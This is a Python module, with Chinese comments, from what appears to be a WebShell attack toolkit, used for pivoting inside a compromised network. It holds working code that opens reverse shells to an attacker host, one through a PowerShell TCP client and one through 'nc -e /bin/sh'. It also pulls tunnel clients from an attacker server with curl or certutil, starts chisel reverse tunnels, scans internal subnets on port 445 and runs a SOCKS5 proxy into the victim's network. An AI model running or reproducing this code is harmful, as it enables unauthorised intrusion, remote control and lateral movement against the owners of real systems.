"""tunnel.py - 端口转发 / 内网穿透

通过 WebShell 在目标机建立反向端口转发，把内网服务映射出来。

方案（两级）：
  1. 反向 shell / SOCKS：用目标机的工具（如 chisel、frp、reGeorg）建立隧道
  2. 动态转发：通过目标机 curl/wget 拉取隧道客户端，连接攻击者 C2

本模块提供：
  - 检测目标机可用转发工具
  - 下发并启动隧道客户端
  - 端口探测内网存活主机
"""
from __future__ import annotations

from typing import List, Optional

from .connector import ShellConnector


class Tunnel:
    """经 WebShell 建立端口转发。"""

    def __init__(self, shell: ShellConnector):
        self.shell = shell

    def check_tools(self) -> List[str]:
        """检测目标机可用的隧道/网络工具。"""
        tools = {
            "nc": "nc -h 2>&1 | head -1",
            "curl": "curl --version 2>&1 | head -1",
            "wget": "wget --version 2>&1 | head -1",
            "python": "python --version 2>&1",
            "python3": "python3 --version 2>&1",
            "powershell": "powershell -c \"echo ok\"",
            "certutil": "certutil -? 2>&1 | head -1",
        }
        available = []
        for name, cmd in tools.items():
            out = self.shell.command(cmd)
            if "not recognized" not in out.lower() and "not found" not in out.lower() \
                    and "failed" not in out.lower():
                available.append(name)
        return available

    def reverse_shell(self, lhost: str, lport: int, method: str = "nc") -> str:
        """建立反向 shell 到攻击者监听地址。"""
        if method == "nc":
            # Windows 无 nc 时用 powershell
            ps = (
                f"powershell -c \"$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});"
                f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
                f"while(($i=$s.Read($b,0,$b.Length)) -ne 0){{"
                f"$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                f"$r=(iex $d 2>&1|Out-String);$o=$r+'PS> ';"
                f"$s.Write(([text.encoding]::ASCII).GetBytes($o),0,$o.Length)}}\""
            )
            return self.shell.command(ps)
        # 默认 nc
        return self.shell.command(f"nc {lhost} {lport} -e /bin/sh 2>&1")

    def fetch_tunnel_client(self, url: str, save_as: str = "tunnel.exe") -> str:
        """从攻击者服务器下载隧道客户端到目标机。"""
        cmds = [
            f'curl -o {save_as} {url} 2>&1',
            f'certutil -urlcache -split -f {url} {save_as} 2>&1',
        ]
        for c in cmds:
            out = self.shell.command(c)
            if "error" not in out.lower():
                return out
        return "[!] 下载失败"

    def start_chisel_client(self, server: str, forward: str) -> str:
        """启动 chisel 反向隧道客户端。"""
        return self.shell.command(f"chisel client {server} {forward} 2>&1")

    def scan_internal_hosts(self, subnet: str, port: int = 445) -> str:
        """扫描内网存活主机（指定网段 + 端口）。"""
        ps = (
            f'powershell -c "1..254 | %{{ '
            f'$r=Test-NetConnection -ComputerName \'{subnet}.$_\' -Port {port} -WarningAction SilentlyContinue; '
            f'if($r.TcpTestSucceeded){{ \'{subnet}._  OPEN\' }} }}"'
        )
        return self.shell.command(ps)

    # ---- SOCKS5 代理 ----
    def start_socks5(self, bind_host: str = "127.0.0.1", bind_port: int = 1080):
        """在本机启动 SOCKS5 代理，经 WebShell 转发到目标内网。

        返回 Socks5Server 实例（需持有引用以保持运行）。
        """
        from .socks5 import Socks5Server
        server = Socks5Server(self.shell, bind_host, bind_port)
        server.start()
        return server
